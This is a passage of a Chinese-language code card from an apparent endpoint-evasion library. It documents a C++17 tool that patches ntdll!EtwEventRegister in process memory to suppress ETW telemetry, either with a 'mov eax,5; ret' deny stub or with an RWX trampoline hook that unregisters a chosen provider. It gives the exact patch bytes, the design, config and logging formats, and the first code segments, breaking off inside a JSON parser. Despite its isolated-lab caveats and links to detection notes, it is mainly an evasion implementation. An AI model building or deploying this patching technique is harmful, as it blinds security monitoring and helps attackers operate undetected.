# ETW EtwEventRegister 返回值篡改 / provider 用户态抑制（R-C2X-197）

语言/运行时：C++17（MSVC x64；仅当前进程） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、MSVC 19.3x（VS 2022 x64 工具集） ｜ 前提与权限：仅自有隔离靶场进程或自建测试虚拟机；在当前进程地址空间运行，无需跨进程权限；`ntdll.dll` 位于 System32、`.text` 页可临时改保护、存在 `EtwEventRegister`/`EtwEventUnregister`/`EtwEventWrite` 导出 ｜ 动作：`GetProcAddress(ntdll, "EtwEventRegister") → 保存原入口字节 → 方案 A（deny）：入口覆写为 B8 05 00 00 00 C3（mov eax, ERROR_ACCESS_DENIED; ret）→ 方案 B（trampoline-filter）：分配 RWX trampoline 复制原入口指令并回跳，入口改写为 48 B8 <hook> FF E0，hook 先调原函数取 RegHandle，按 <PROVIDER_GUID> 匹配后调用 EtwEventUnregister(RegHandle) 并清零句柄 → 补丁前后各注册/写入对照 → 恢复入口并释放 trampoline` ｜ 占位符：`<CONFIG_FILE>`、`<LOG_LEVEL>`、`<PROVIDER_GUID>`、`<PATCH_MODE>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-197 的完整可编译 C++17 单文件实现，源文件保存为 `EtwEventRegister返回值篡改.cpp`（UTF-8 无 BOM）。程序只在**自己的当前进程**内定位 `ntdll.dll` 的 `EtwEventRegister` 导出，保存入口原始字节，再按 `<PATCH_MODE>` 选择两种用户态抑制方案之一：

- **`deny`（方案 A）**：把入口覆写为 6 字节桩 `B8 05 00 00 00 C3`（`mov eax, ERROR_ACCESS_DENIED; ret`）。之后任何经过该入口的 provider 注册都得到 `ERROR_ACCESS_DENIED`（5），拿不到有效 `RegHandle`，调用方若按其返回码处理就会跳过写入，后续 `EventWrite*` 拿 0 句柄变为无效果。
- **`trampoline-filter`（方案 B）**：在自备 RWX 页构造 trampoline（复制入口前若干条完整指令 + 绝对跳回原函数），入口改写为 `48 B8 <hook 地址> FF E0`（`mov rax, imm64; jmp rax`）。hook 先经 trampoline 调用原函数取得真实 `RegHandle`，若 `ProviderId` 命中 `<PROVIDER_GUID>` 且句柄非 0，则调用 `ntdll!EtwEventUnregister` 注销该句柄并把调用方的 `RegHandle` 清零；不匹配的 provider 原样放行。

程序在补丁前先注册目标 provider 并写出基线事件，再安装补丁并触发：补丁前已注册的句柄在补丁后仍能写入（对应清单行的失败分支「provider 在补丁前已注册」）；补丁后新注册的目标 provider 在 `deny` 模式下注册失败、在 `trampoline-filter` 模式下句柄被清零，未匹配的对照 provider 在过滤模式下仍取得非 0 句柄。程序结束后恢复入口原字节、释放 trampoline，并在恢复后再注册一次以验证入口复原。用途是在隔离靶场中对照两种方案对**进程内 provider 注册/注销事件**与**指定 provider 事件在会话中缺失**的影响，理解用户态 ETW 抑制为何只覆盖补丁后注册、为何不触碰内核 provider 与其他进程。

本卡只改当前自有进程的内存，不跨进程注入，不修改磁盘 `ntdll.dll`，不启动、不停止或改写任何 ETW 会话，不写 `.etl`；不写注册表、服务或计划任务，不针对第三方安全产品，不写真实地址、令牌、凭据或密钥，不提交二进制。补丁与 trampoline 只存在于进程运行期间，进程退出即消失。所有示例只使用本机回环、自建测试进程、占位符与隔离测试 GUID。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」；写法与注释按 [写作规范](../../../../../项目文档/写作规范.md)。机制与观测依据库内 [ETW 架构与绕过：检测映射](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/检测映射.md) 第 2.2、2.3 节与 [机制与源码拆解](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/机制与源码拆解.md)，注册/注销/写入语义对照库内归档 [EventRegister function](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/上游原文/sdk-api/sdk-api-src/content/evntprov/nf-evntprov-eventregister.md) 与 [EventUnregister function](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/上游原文/sdk-api/sdk-api-src/content/evntprov/nf-evntprov-eventunregister.md)；同主题入口补丁卡对照 [EtwEventWriteString 补丁](../../../../检测响应/免杀与终端规避/代码卡/规避/ETW/EtwEventWriteString补丁.md)（R-C2X-195）与 [EtwEventWrite 补丁](../../../../检测响应/免杀与终端规避/代码卡/规避/ETW/EtwEventWrite补丁.md)（R-C2X-31）。以上均为静态阅读与文档核对，本卡**未编译、未运行、未采集实机事件**，证据状态为 `文档核对`，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **`EventRegister` 原型、返回码与失败时句柄清零**。公开文档 `advapi32!EventRegister` 的原型为 `ULONG EventRegister(LPCGUID ProviderId, PENABLECALLBACK EnableCallback, PVOID CallbackContext, PREGHANDLE RegHandle)`，成功返回 `ERROR_SUCCESS`（0），失败时**把 `RegHandle` 置 0**，使后续 `EventWrite` 与 `EventUnregister` 对 0 句柄无效果（见归档文档第 105–112、159–164 行）。x64 统一调用约定下四个参数依次在 `RCX`、`RDX`、`R8`、`R9`，`REGHANDLE` 为 `ULONG64`；本卡动态解析 `ntdll!EtwEventRegister`，按此原型以函数指针调用，不链 `ntdll.lib` 或 `advapi32.lib`。`ntdll!EtwEventRegister` 未经公开文档单独列出，名称与转发关系来自公开逆向共识与 ntdll 导出表，未在目标构建上反汇编核对；`GetProcAddress` 非空只证明导出名存在。
2. **方案 A 的 6 字节桩不写 `RegHandle`**。`B8 05 00 00 00 C3` 只执行 `mov eax, 5` 与 `ret`，不触碰 `RCX`/`RDX`/`R8`/`R9`，所以**调用方传入的 `RegHandle` 变量保持原值**，不会像真实 `EventRegister` 失败那样被自动清零（真实实现会写 `*RegHandle = 0`）。若调用方没有先把句柄变量初始化为 0，可能带着未初始化值继续运行；本程序每次调用前都把句柄局部变量置 0，并在日志中记录 `handle_zero`。这个差异也是检测与判读要点：调用方若检查返回值，会看到 `ERROR_ACCESS_DENIED`（5）；若忽略返回值，则只表现为事件缺失或写入失败。清单行所说的「provider 拿不到句柄且后续 EventWrite* 直接失败」按此路径成立，具体返回码以目标构建实测为准，本卡只记录原始状态码、不把它当作唯一判据。
3. **`ERROR_ACCESS_DENIED`（5）与 `ERROR_SUCCESS`（0）的语义差**。文档明确多数生产代码把 ETW 注册失败视为非关键功能并忽略返回值（归档文档第 107–112 行），因此方案 A 返回 5 后：检查返回值的 provider/框架会跳过注册或按失败禁用自身事件；忽略返回值的 provider 仍会以 0 句柄调用 `EventWrite`/`EventWriteTransfer`/`EventWriteEx`，按文档语义这些写入无效果，事件在会话中消失而进程不报错。若某 provider 未初始化句柄，则属未定义/自担风险分支，不在本卡断言范围内。
4. **方案 B 的 trampoline 与入口 12 字节跳转**。x64 无法用 5 字节 `E9 rel32` 覆盖常见 `ntdll` 入口后安全跳回，故本卡用 12 字节 `48 B8 imm64 FF E0` 写入口；被覆盖的前若干条指令必须完整复制到 trampoline，不能切断指令，也不能含 RIP 相对寻址或相对跳转/调用（复制后位移失效）。本卡内置最小 x64 指令长度解码器，只接受常见序言指令（`push`/`sub rsp`/`mov [rsp+..]`/`lea` 等），遇到不支持或相对寻址指令即拒绝并退出 3（`E_VERIFY`）；真实 `EtwEventRegister` 序言随 Windows 构建变化，属需在目标版本核对的前置条件。trampoline 页以 `PAGE_EXECUTE_READWRITE` 分配（`VirtualAlloc`），本身是显眼的内存特征；hook 回调内只做原子计数与转发，不写日志、不做可警告等待，避免在 loader lock 或高并发注册路径上重入。
5. **入口已有钩子的初步检查与局限**。安装前检查入口首字节是否为 `E9`（相对跳转）或 `FF 25`（间接跳转），若是则视为已被 EDR/安全产品或其它工具 hook，记录 `hook.reject` 并退出 3，不覆盖。该检查只覆盖最常见的两种跳转型 hook，不如与磁盘 `System32\ntdll.dll` 导出字节逐字节比对完整；需要更强校验时按 [EtwEventWriteString 补丁](../../../../检测响应/免杀与终端规避/代码卡/规避/ETW/EtwEventWriteString补丁.md)（R-C2X-195）「调用链关键约定」第 2–3 条的磁盘 PE 导出解析与入口字节对照方式扩展，本卡不重复实现。若入口已被热补丁或其它方式修改但首字节不是上述两种，可能仍会写入失败或破坏他人钩子，属于需在隔离快照中先核对的边界。
6. **方案 C 的作用范围**。两种方案都只作用于**补丁安装之后**经过本进程 `ntdll!EtwEventRegister` 的新注册：补丁前已经注册的 provider 持有有效句柄，其 `EventWrite*` 不经 `EtwEventRegister`，事件继续产出（本程序用跨补丁保留的 `preHandle` 做对照）；使用 `RegisterTraceGuids` 的 classic MOF/WPP provider 走另一条注册入口，不受本卡影响；内核 provider、ETW-TI、Sysmon、EventLog 服务、其他进程与磁盘文件均不受影响。卸载时恢复入口原字节并释放 trampoline，但**已被过滤的 provider 手里的句柄仍为 0**，不会自动恢复事件；按清单行要求，需要重启宿主进程让 provider 重新注册（或由宿主重新调用 `EventRegister`），本程序在恢复入口后仅做一次新的注册验证以证明入口复原。
7. **`--selftest` 只读模式**。只解析并合并四层配置、校验 `<PROVIDER_GUID>` 与 `<PATCH_MODE>`，向 `stdout` 输出计划摘要；**不加载 `ntdll` 导出、不调用 `VirtualAlloc`/`VirtualProtect`、不注册 provider、不触发事件、不写任何内存**。`--hold-ms` 只在正式运行且补丁生效期间睡眠，默认 0，用于让外部隔离靶场自建 ETW 会话在补丁窗口内挂上采集器；程序本身不建会话。

## 配置、占位符与日志

占位符按 D02 第 2 节，只列本卡用到的项：D02 已有 `<CONFIG_FILE>`、`<LOG_LEVEL>`，以及按需求行与 D02 命名规则在卡内声明的 `<PROVIDER_GUID>`、`<PATCH_MODE>`（跨卡复用前应先登记到 D02 第 2 节并同步 D18 术语表）。本卡只改当前进程，不涉及 `<TARGET_PID>` 等未用占位符。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 编译期宏 | 命令行 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- | --- |
| `<CONFIG_FILE>`（D02 2.4） | path，默认 `./cskf.json`；入口路径 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB、UTF-8 无 BOM、顶层对象、拒绝重复键与尾随内容 |
| `<LOG_LEVEL>`（D02 2.4） | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | `stderr` JSON Lines 过滤级别，低于该级别不写 |
| `<PROVIDER_GUID>`（本卡新增） | GUID 字符串，默认 `{7B7C1A20-C5E4-4F2A-9D3B-5A1E6F0C2D4B}`（虚构隔离测试 GUID）；可带花括号，36 字符 `8-4-4-4-12` 十六进制 | `provider_guid` | `CSKF_PROVIDER_GUID` | `CSKF_PROVIDER_GUID_DEFAULT` | `--provider-guid` | `trampoline-filter` 模式匹配的目标 provider；`deny` 模式只记日志与做基线注册，不用于过滤；只写自备测试 GUID，不填系统或第三方 provider |
| `<PATCH_MODE>`（本卡新增） | enum，默认 `deny`；取值 `deny`、`trampoline-filter` | `patch_mode` | `CSKF_PATCH_MODE` | `CSKF_PATCH_MODE_DEFAULT` | `--patch-mode` | 选择入口覆盖方案：`deny` 写 6 字节拒绝桩，`trampoline-filter` 装 trampoline + 过滤 hook |

本卡自有程序选项（不是 D02 占位符）：`--selftest`（只读配置与计划输出）、`--hold-ms <ms>`（补丁生效后的保持窗口，0–60000，默认 0，供外部采集器观察事件断档）、`--help`（打印用法退出 0）。合并顺序：命令行 > `CSKF_*` 环境变量（非空才生效）> JSON 字段 > 编译期默认宏。错误分类：未知参数、缺值、空值、`log_level` 非枚举、`patch_mode` 非枚举、`provider_guid` 格式非法、`--hold-ms` 非数字或越界、显式配置不存在退出 1（`E_ARG`）；JSON 语法错误、BOM、空文件、非 UTF-8、重复键、顶层非对象、尾随内容、超 1 MiB 退出 3（`E_JSON`）；已知字段类型不是字符串退出 3（`E_VERIFY`）；配置文件读取被拒或 `VirtualProtect`/`VirtualAlloc` 被拒退出 4（`E_PERM`）；`EtwEventRegister` 导出缺失按 `E_NOT_FOUND` 退出 1 并提示回退到写入路径补丁卡（R-C2X-195/R-C2X-31）；其它 I/O 与未预期异常退出 2（`E_INTERNAL`）。

隔离靶场 `cskf.json` 示例（字段只含本卡用到项，合法 JSON，可用 `jq -e . cskf.json` 校验；不含真实令牌、凭据与主机信息）：

```json
{
  "log_level": "INFO",
  "patch_mode": "deny",
  "provider_guid": "{7B7C1A20-C5E4-4F2A-9D3B-5A1E6F0C2D4B}"
}
```
条件：仅在隔离靶场临时目录使用，测试后删除，不提交入库；`patch_mode` 取 `deny` 或 `trampoline-filter`；`provider_guid` 必须是自备测试 GUID；默认配置不存在时跳过 JSON 层并记 WARN。JSON 块按 RFC 8259 不支持注释与尾随逗号，解释写在本段正文。
检测/噪声：读取配置不产生内存改写、provider 注册或事件触发；`config.loaded` 只记日志级别、模式、GUID 文本、保持毫秒数与是否加载 JSON，不打印配置文件原文；未知字段只记一次字段名告警（截断到 64 字符）。

`stderr` 日志按 D02 第 4 节输出 JSON Lines，不新增固定字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `etwregtamper`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字节）；可选 `err`、`bytes`（本次写入字节数）。事件名：`config.default_missing`、`config.unknown`、`config.loaded`、`fatal`、`selftest.begin`、`selftest.ok`、`module.loaded`、`export.absent`、`export.resolved`、`entry.checked`、`hook.reject`、`provider.baseline_registered`、`trigger.baseline_write`、`patch.protect`（DEBUG）、`patch.applied`、`patch.hold`、`trigger.pre_registered_write`、`trigger.deny_register`、`trigger.filter_result`、`trigger.filter_pass`、`trigger.post_write`、`hook.counters`、`provider.unregistered`、`patch.restored`、`patch.rollback`、`patch.rollback_failed`、`trigger.after_restore`、`flow.ok`。这些是**本程序自产日志**，不是 ETW 会话或系统遥测记录；事件是否真正到达会话要由外部隔离靶场自建 ETW 会话采集对照。

一条虚构的成功流程日志示例（时间、RVA、状态码均为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.120Z","level":"INFO","component":"etwregtamper","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: log_level=INFO patch_mode=deny provider={7B7C1A20-C5E4-4F2A-9D3B-5A1E6F0C2D4B} hold_ms=0 json_loaded=1 selftest=0"}
{"ts":"2026-12-23T08:00:00.122Z","level":"INFO","component":"etwregtamper","event":"module.loaded","session_id":"","task_id":"","rc":0,"msg":"ntdll.dll loaded from System32"}
{"ts":"2026-12-23T08:00:00.123Z","level":"INFO","component":"etwregtamper","event":"export.resolved","session_id":"","task_id":"","rc":0,"msg":"EtwEventRegister resolved rva=0x000A2C40"}
{"ts":"2026-12-23T08:00:00.124Z","level":"INFO","component":"etwregtamper","event":"entry.checked","session_id":"","task_id":"","rc":0,"msg":"entry bytes=48 89 5C 24 08 57 48 83 protect=0x00000020"}
{"ts":"2026-12-23T08:00:00.126Z","level":"INFO","component":"etwregtamper","event":"provider.baseline_registered","session_id":"","task_id":"","rc":0,"msg":"target provider registered before patch status=0x00000000 handle_nonzero=1"}
{"ts":"2026-12-23T08:00:00.127Z","level":"INFO","component":"etwregtamper","event":"trigger.baseline_write","session_id":"","task_id":"","rc":0,"msg":"baseline EventWrite status=0x00000000"}
{"ts":"2026-12-23T08:00:00.129Z","level":"INFO","component":"etwregtamper","event":"patch.applied","session_id":"","task_id":"","rc":0,"msg":"deny stub applied: mov eax, ERROR_ACCESS_DENIED; ret","bytes":6}
{"ts":"2026-12-23T08:00:00.130Z","level":"INFO","component":"etwregtamper","event":"trigger.pre_registered_write","session_id":"","task_id":"","rc":0,"msg":"pre-registered handle EventWrite after patch status=0x00000000"}
{"ts":"2026-12-23T08:00:00.131Z","level":"INFO","component":"etwregtamper","event":"trigger.deny_register","session_id":"","task_id":"","rc":0,"msg":"post-patch register status=0x00000005 handle_zero=1"}
{"ts":"2026-12-23T08:00:00.132Z","level":"INFO","component":"etwregtamper","event":"trigger.post_write","session_id":"","task_id":"","rc":0,"msg":"post-patch EventWrite with returned handle status=0x00000006 handle_valid=0"}
{"ts":"2026-12-23T08:00:00.133Z","level":"INFO","component":"etwregtamper","event":"provider.unregistered","session_id":"","task_id":"","rc":0,"msg":"pre-registered handle unregistered status=0x00000000"}
{"ts":"2026-12-23T08:00:00.134Z","level":"INFO","component":"etwregtamper","event":"patch.restored","session_id":"","task_id":"","rc":0,"msg":"EtwEventRegister entry restored","bytes":6}
{"ts":"2026-12-23T08:00:00.136Z","level":"INFO","component":"etwregtamper","event":"trigger.after_restore","session_id":"","task_id":"","rc":0,"msg":"post-restore register ok write=0x00000000"}
{"ts":"2026-12-23T08:00:00.137Z","level":"INFO","component":"etwregtamper","event":"flow.ok","session_id":"","task_id":"","rc":0,"msg":"EtwEventRegister suppression demo finished; entry restored"}
```
条件：仅在已授权隔离靶场运行；`stderr` 重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验；`patch.protect` 为 `DEBUG`，默认 `INFO` 级别不输出。
检测/噪声：日志为本程序自产记录，不是系统遥测；`msg` 只含阶段、GUID、状态码与字节数，不含真实地址、凭据或密钥；示例中的 RVA、入口字节与 `EventWrite` 返回码为虚构示意，实际值随 Windows 构建变化，不得把示例中的 `0x00000006` 当作固定返回值。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 成功；补丁安装、基线/补丁后/过滤/恢复后触发、入口还原与 provider 注销全部成功 |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知参数或缺值、`log_level`/`patch_mode` 非枚举、`provider_guid` 格式非法、`--hold-ms` 越界、显式 `--config`/`CSKF_CONFIG` 不存在（`E_ARG`）；`EtwEventRegister` 导出缺失并提示回退到写入路径补丁卡（`E_NOT_FOUND`） |
| 2 | `E_INTERNAL` | 非权限类 `VirtualQuery`/`VirtualProtect`/`VirtualAlloc`/`FlushInstructionCache` 失败、非权限配置读取失败、`main` 兜底未预期异常；本卡不联网，不产生 `E_NET`/`E_TIMEOUT` |
| 3 | `E_JSON` / `E_VERIFY` | 配置 JSON 语法错误、BOM、空文件、非 UTF-8、重复键、顶层非对象、尾随内容、超 1 MiB（`E_JSON`）；配置字段类型非字符串、非 x64 构建、`ntdll` 不在 System32、导出地址不在 `ntdll` 映像内、入口页非 `MEM_IMAGE`/已提交/可执行、入口首字节疑似已有跳转 hook、入口已是目标拒绝桩、序言无法解码复制、基线注册失败、恢复后注册仍失败（`E_VERIFY`） |
| 4 | `E_PERM` | 配置读取被拒；`VirtualProtect` 改入口页保护或还原保护返回 `ERROR_ACCESS_DENIED`/`ERROR_NOACCESS`；`VirtualAlloc` 分配 trampoline 页被拒；入口恢复失败（`E_PERM`） |

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS EtwEventRegister返回值篡改.cpp kernel32.lib`（MSVC 19.3x 及以上，VS 2022 x64 工具；Windows SDK 10.0.22621；输出 `EtwEventRegister返回值篡改.exe`，编译产物不提交；MinGW-w64 语法检查可用 `g++ -std=c++17 -Wall -Wextra -fsyntax-only EtwEventRegister返回值篡改.cpp`）。

校验：`EtwEventRegister返回值篡改.exe --selftest`（只读配置与计划输出，期望 `stdout` 最后一行以 `selftest ok:` 开头、退出码 0；`stderr` 为 D02 JSON Lines，可用 `2>verify.jsonl` 后 `jq -c . verify.jsonl` 校验；非法参数/配置分别退出 1、3、4；本卡未编译运行，未做靶场实测）。

## 代码单元

源码按职责分为 11 段，下方每段依次给出解析、代码块与紧邻的 `条件：`、`检测/噪声：` 两行；各段按源码顺序拼合（去掉各块首行的 `// EtwEventRegister返回值篡改.cpp 第 n/11 段` 注释）即得可由 `构建：`/`校验：` 命令处理的单文件程序 `EtwEventRegister返回值篡改.cpp`。第 1–3 段为文件头、常量与 JSON/日志工具，第 4–5 段为命令行、配置文件与四层合并、ntdll 导出解析，第 6–8 段为指令解码与 trampoline、钩子回调、补丁写入与回滚，第 9–10 段为触发序列与主流程/只读自检，第 11 段为入口与异常兜底。注释按 [写作规范](../../../../../项目文档/写作规范.md)「详尽注释」与 D02 第 7.1 节补写，只写意图、约束与失败走向。

### 1. 文件头、编译期默认值、常量、受控异常类型与 UTF-8 校验

本段给出 `EtwEventRegister返回值篡改.cpp` 的编译前提、头文件、四个 D02 编译期默认宏、拒绝桩与 12 字节跳转常量、自备对照 provider GUID、`EVENT_DESCRIPTOR` 兼容布局、ntdll 函数原型、全局钩子状态、`CardError` 异常类型，以及供配置加载使用的严格 UTF-8 校验函数 `isValidUtf8`。全局变量位于当前 EXE 映像，不参与任何代码改写；所有默认值仅在命令行、环境变量与 JSON 均未提供时兜底。

```cpp
// EtwEventRegister返回值篡改.cpp 第 1/11 段：文件头、编译期默认值、常量、受控异常类型与 UTF-8 校验
// EtwEventRegister返回值篡改.cpp — R-C2X-197：ETW ntdll!EtwEventRegister 入口改写与 provider 用户态抑制
// 调用链：GetModuleHandleW("ntdll.dll") -> GetProcAddress("EtwEventRegister") -> 保存原入口字节 ->
//   模式 deny：入口覆写为 B8 05 00 00 00 C3（mov eax, ERROR_ACCESS_DENIED; ret）;
//   模式 trampoline-filter：构造 trampoline 复制原入口指令并回跳，入口改写为 48 B8 <hook> FF E0，
//   命中 <PROVIDER_GUID> 时调用 EtwEventUnregister(RegHandle) 并把 RegHandle 清零 -> 卸载时恢复入口。
// 选项：--config <file>、--log-level <level>、--patch-mode <deny|trampoline-filter>、
//       --provider-guid <guid>、--hold-ms <ms>、--selftest、--help。
// 配置（D02）：命令行 > CSKF_* 环境变量 > JSON 字段 > 编译期默认宏；stderr JSON Lines；退出码 0–4。
// 安全边界：仅限已授权隔离靶场/自建测试虚拟机/自有进程；不跨进程、不改磁盘 ntdll.dll、
//           不启动或停止 ETW 会话；示例只使用占位符与隔离值，不写真实地址、凭据与密钥。
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00  // Windows 10 及以上 API
#endif
#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#ifndef NOMINMAX
#define NOMINMAX
#endif
#include <windows.h>
#include <algorithm>
#include <atomic>
#include <cctype>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <cwchar>
#include <exception>
#include <string>
#include <vector>

// D02 四层配置的编译期兜底默认值；仅隔离靶场用途，可被命令行、环境变量与 JSON 覆盖。
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_PATCH_MODE_DEFAULT
#define CSKF_PATCH_MODE_DEFAULT "deny"
#endif
#ifndef CSKF_PROVIDER_GUID_DEFAULT
#define CSKF_PROVIDER_GUID_DEFAULT "{7B7C1A20-C5E4-4F2A-9D3B-5A1E6F0C2D4B}"
#endif

namespace {
// kMaxCfgBytes：D02 配置上限 1 MiB；kDenyStubLen=6 对应 mov eax,5; ret 的 6 字节桩。
constexpr size_t kMaxCfgBytes = 1048576;
constexpr size_t kDenyStubLen = 6;        // B8 05 00 00 00 C3
constexpr size_t kJumpStubLen = 12;       // 48 B8 <imm64> FF E0
constexpr size_t kMaxPrologueCopy = 32;   // trampoline 最多复制 32 字节入口指令
constexpr DWORD kMaxHoldMs = 60000;       // 补丁保持窗口上限，便于外部采集器观察
// kDenyStub：mov eax, ERROR_ACCESS_DENIED(5); ret；只改 EAX，不写 RegHandle 输出参数。
const BYTE kDenyStub[kDenyStubLen] = {0xB8, 0x05, 0x00, 0x00, 0x00, 0xC3};
// 自备对照 Provider：与默认目标 GUID 仅末段不同，用来验证过滤模式未命中时放行。
const char kOtherProviderGuid[] = "{7B7C1A20-C5E4-4F2A-9D3B-5A1E6F0C4C}";
// 测试事件描述符（与 EVENT_DESCRIPTOR 布局一致：16 字节；EventWrite 只传 0 个用户数据）。
struct LabEventDescriptor {
    USHORT Id;
    UCHAR Version;
    UCHAR Channel;
    UCHAR Level;
    UCHAR Opcode;
    USHORT Task;
    ULONGLONG Keyword;
};
static_assert(sizeof(LabEventDescriptor) == 16, "EVENT_DESCRIPTOR layout mismatch");

// CardError：把 D02 退出码（0–4）与错误短码（E_*）携带到 main 统一写 fatal 日志。
struct CardError {
    int code;
    const char* shortCode;
    std::string detail;
    CardError(int c, const char* s, std::string d) : code(c), shortCode(s), detail(std::move(d)) {}
};

// ntdll 导出原型：REGHANDLE 为 ULONG64，ProviderId 为 const GUID*；x64 统一调用约定。
using PFN_EtwEventRegister = ULONG (NTAPI*)(const GUID*, PVOID, PVOID, PULONG64);
using PFN_EtwEventUnregister = ULONG (NTAPI*)(ULONG64);
using PFN_EtwEventWrite = ULONG (NTAPI*)(ULONG64, const void*, ULONG, const void*);

enum class PatchMode { Deny, TrampolineFilter };
enum class LogLevel { Debug = 0, Info = 1, Warn = 2, Error = 3 };

// Config：四层合并后的最终配置，由 loadConfig 产出并传给各阶段。
struct Config {
    LogLevel logLevel = LogLevel::Info;
    PatchMode mode = PatchMode::Deny;
    GUID providerGuid{};
    std::string providerGuidText;
    DWORD holdMs = 0;
    bool selftest = false;
    bool help = false;
    bool jsonLoaded = false;
    std::string configPath;
};

// 全局函数指针与钩子计数：钩子回调内只做原子更新，不在注册路径上写日志。
PFN_EtwEventRegister g_pfnOrigRegister = nullptr;      // ntdll!EtwEventRegister 原始入口
PFN_EtwEventUnregister g_pfnOrigUnregister = nullptr;  // ntdll!EtwEventUnregister 原始入口
PFN_EtwEventWrite g_pfnOrigWrite = nullptr;            // ntdll!EtwEventWrite 原始入口
PFN_EtwEventRegister g_pfnOrigStub = nullptr;          // trampoline 中「复制序言 + 回跳原函数」入口
GUID g_targetGuid{};                                   // 过滤模式下命中的目标 Provider GUID
std::atomic<uint64_t> g_hookCalls{0};                  // 钩子被调用次数
std::atomic<uint64_t> g_hookMatched{0};                // 命中并注销清零的次数
std::atomic<uint64_t> g_hookPassed{0};                 // 未命中或无需处理的放行次数
std::atomic<uint32_t> g_hookLastStatus{0};             // 原函数最近一次返回状态
LogLevel g_logLevel = LogLevel::Info;                  // 日志过滤级别（合并后写入）
const char* const kComponent = "etwregtamper";         // D02 日志 component 短名

// isValidUtf8：严格检查多字节序列，拒绝孤立续字节、过长编码、代理区码点与越界码点。
bool isValidUtf8(const std::string& s) {
    size_t i = 0;
    while (i < s.size()) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }  // ASCII 直接通过
        size_t need = 0;
        unsigned cp = 0, minCp = 0;
        // 按首字节确定后续字节数与码点下界（用于拒绝过长编码）
        if (c >= 0xC2 && c <= 0xDF) { need = 1; cp = c & 0x1F; minCp = 0x80; }
        else if (c >= 0xE0 && c <= 0xEF) { need = 2; cp = c & 0x0F; minCp = 0x800; }
        else if (c >= 0xF0 && c <= 0xF4) { need = 3; cp = c & 0x07; minCp = 0x10000; }
        else return false;  // 0xC0/0xC1/0xF5-0xFF 均非法
        if (need > s.size() - i - 1) return false;  // 后续字节不足
        for (size_t j = 1; j <= need; ++j) {
            unsigned char b = static_cast<unsigned char>(s[i + j]);
            if ((b & 0xC0) != 0x80) return false;  // 续字节格式不符
            cp = (cp << 6) | (b & 0x3F);
        }
        // 拒绝过长编码、代理区与超过 Unicode 上限的码点
        if (cp < minCp || cp > 0x10FFFF || (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        i += need + 1;
    }
    return true;
}
}  // namespace
```

条件：见卡头前提；编译须为 x64（源码在第 10 段用 `#ifndef _WIN64` 拒绝 32 位）；仅本进程内存，不依赖网络、证书或外部服务。
检测/噪声：本段仅声明常量、全局状态与纯函数 `isValidUtf8`，不执行系统调用，不产生可观测行为。

### 2. JSON 解析器

本段实现 D02 配置文件所需的最小 RFC 8259 顶层对象解析器：支持字符串（含 `\uXXXX` BMP 转义）、数值、布尔、`null` 与嵌套容器跳过，拒绝重复键、尾随内容、控制字符与孤立代理项；嵌套值标为 `other`，由后续字段校验按类型错误处理。解析失败统一由调用方映射为退出 3（`E_JSON`）；UTF-8 校验由第 1 段的 `isValidUtf8` 在解析前完成。

```cpp
// EtwEventRegister返回值篡改.cpp 第 2/11 段：JSON 解析器
// JsonField：解析后的顶层字段；type 0=string 1=number 2=bool 3=other(null/array/object)。
struct JsonField {
    std::string key;
    int type = 3;
    std::string value;
};

// JsonParser：仅解析顶层对象的递归下降解析器；错误信息带字节位置，便于对照配置定位。
class JsonParser {
public:
    explicit JsonParser(const std::string& s) : s_(s), pos_(0) {}

    // parseObject：成功写出字段列表并返回 true；失败时 err 填入原因与位置。
    bool parseObject(std::vector<JsonField>& out, std::string& err) {
        skipWs();
        if (!consume('{')) return fail(err, "root is not object");
        skipWs();
        if (peek() == '}') {
            ++pos_;
            skipWs();
            if (pos_ != s_.size()) return fail(err, "trailing content");
            return true;
        }
        for (;;) {
            skipWs();
            std::string key;
            if (!parseString(key, err)) return false;  // 键必须是字符串
            skipWs();
            if (!consume(':')) return fail(err, "missing colon");
            skipWs();
            JsonField f;
            f.key = key;
            if (!parseValue(f, err)) return false;
            // 拒绝重复键，避免同一字段出现两种解释
            for (const auto& e : out) {
                if (e.key == key) return fail(err, "duplicate key");
            }
            out.push_back(std::move(f));
            skipWs();
            if (consume(',')) continue;
